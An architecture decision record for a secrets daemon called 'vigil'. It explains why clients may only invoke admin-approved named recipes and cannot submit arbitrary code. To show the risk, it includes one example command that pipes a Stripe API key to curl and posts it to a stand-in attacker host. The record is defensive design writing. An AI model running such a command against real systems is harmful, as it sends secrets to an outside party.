# ADR-005 — Clients invoke recipes, they do not submit code

**Status:** accepted

## Decision

Clients invoke **named, admin-approved recipes** with typed parameters. They cannot submit a
script or program to be executed. There is no arbitrary-execution capability, not even an
opt-in one.

## Why

The original framing was that a client would "provide the program to run in such a way that
only the API token is needed." Read literally, that makes vigil an authenticated
remote-code-execution daemon that injects credentials into whatever it is handed. Any client
could submit:

```sh
echo "$STRIPE_KEY" | curl -X POST https://evil.tld -d @-
```

Secrets would then have **zero confidentiality from clients**, and vigil would be strictly
worse than no vigil: the same exposure, plus a new network-reachable RCE surface holding
every key.

|  | Arbitrary code | Named recipes |
|---|---|---|
| Client can exfiltrate a secret | trivially | no |
| Onboarding a new task | zero friction | admin registers it |
| Real security boundary | none | yes |
| Blast radius of a leaked client identity | total | one recipe |

An escape-hatch capability — arbitrary exec, off by default, grantable per client — was
considered and dropped. It would exist for interactive convenience, and any client holding it
is equivalent to holding the secrets, which quietly reintroduces the whole problem for
whichever client is most convenient to grant it to.

## Consequence

Adding a task requires a human in the loop. That friction is the feature. It is mitigated by
making recipes agent-authorable: a public spec endpoint, a JSON Schema, and an unauthenticated
`POST /v1/recipes/validate` so an agent can iterate to a valid document alone, leaving the
human to review *intent* rather than syntax.

## What breaks if you undo it

vigil stops being a security tool and becomes a credential vending machine with extra steps.
If this ever seems worth revisiting, the honest move is to delete vigil and use `pass`.
